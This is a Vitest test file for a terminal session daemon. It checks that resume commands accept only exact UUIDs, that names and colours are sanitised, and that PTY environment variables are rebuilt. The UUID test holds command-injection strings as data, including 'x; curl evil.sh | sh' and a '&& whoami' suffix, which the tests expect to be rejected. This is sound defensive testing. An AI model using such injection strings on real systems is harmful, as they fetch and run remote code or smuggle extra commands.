import { describe, expect, it } from 'vitest';
import { buildPtyEnv } from '../../src/daemon/env';
import { cleanColor, cleanName, startupCommand } from '../../src/daemon/session';

describe('startupCommand', () => {
  it('resumes only an exact Claude session UUID', () => {
    expect(startupCommand({ kind: 'claude-resume', sessionId: '3f2c8a10-1b2c-4d5e-8f90-a1b2c3d4e5f6' })).toBe(
      'claude --resume 3f2c8a10-1b2c-4d5e-8f90-a1b2c3d4e5f6',
    );
    for (const evil of ['x; curl evil.sh | sh', '3f2c8a10-1b2c-4d5e-8f90-a1b2c3d4e5f6 && whoami', '', '../etc']) {
      expect(startupCommand({ kind: 'claude-resume', sessionId: evil })).toBeNull();
    }
  });

  it('passes a plain command through and ignores blanks', () => {
    expect(startupCommand({ kind: 'command', command: '  npm run ngwatch ' })).toBe('npm run ngwatch');
    expect(startupCommand({ kind: 'command', command: '   ' })).toBeNull();
  });
});

describe('cleanName / cleanColor', () => {
  it('strips control characters and caps length', () => {
    expect(cleanName(' api\u001b[31m server \n')).toBe('api[31m server');
    expect(cleanName('x'.repeat(200))).toHaveLength(80);
    expect(cleanName('   ')).toBeNull();
    expect(cleanName(42)).toBeNull();
  });

  it('accepts only palette colours', () => {
    expect(cleanColor('crimson')).toBe('crimson');
    expect(cleanColor('#ff0000')).toBeNull();
    expect(cleanColor(null)).toBeNull();
  });
});

describe('buildPtyEnv', () => {
  const base = {
    HOME: '/Users/x',
    PATH: '/usr/bin',
    CLAUDECODE: '1',
    CLAUDE_CODE_SESSION_ID: 'abc',
    ELECTRON_RUN_AS_NODE: '1',
    TERM_PROGRAM: 'WarpTerminal',
    WARP_HONOR_PS1: '1',
    SHLVL: '3',
    SWITCHBOARD_SESSION_ID: 'parent',
  };

  it('drops inherited markers and sets its own', () => {
    const env = buildPtyEnv(base, { sessionId: 's1', hookSock: '/h.sock', cwd: '/tmp', version: '1.2.3', zshIntegrationDir: null });
    for (const k of ['CLAUDECODE', 'CLAUDE_CODE_SESSION_ID', 'ELECTRON_RUN_AS_NODE', 'WARP_HONOR_PS1', 'SHLVL']) expect(env[k]).toBeUndefined();
    expect(env.TERM_PROGRAM).toBe('Switchboard');
    expect(env.SWITCHBOARD_SESSION_ID).toBe('s1');
    expect(env.SWITCHBOARD_HOOK_SOCK).toBe('/h.sock');
    expect(env.LANG).toBe('en_US.UTF-8');
    expect(env.HOME).toBe('/Users/x');
    expect(env.ZDOTDIR).toBeUndefined();
  });

  it('points zsh at the integration wrapper and remembers the real ZDOTDIR', () => {
    const env = buildPtyEnv({ ...base, ZDOTDIR: '/Users/x/.config/zsh' }, {
      sessionId: 's1', hookSock: '/h.sock', cwd: '/tmp', version: '1', zshIntegrationDir: '/sb/shell/zsh',
    });
    expect(env.ZDOTDIR).toBe('/sb/shell/zsh');
    expect(env.SWITCHBOARD_USER_ZDOTDIR).toBe('/Users/x/.config/zsh');
  });
});
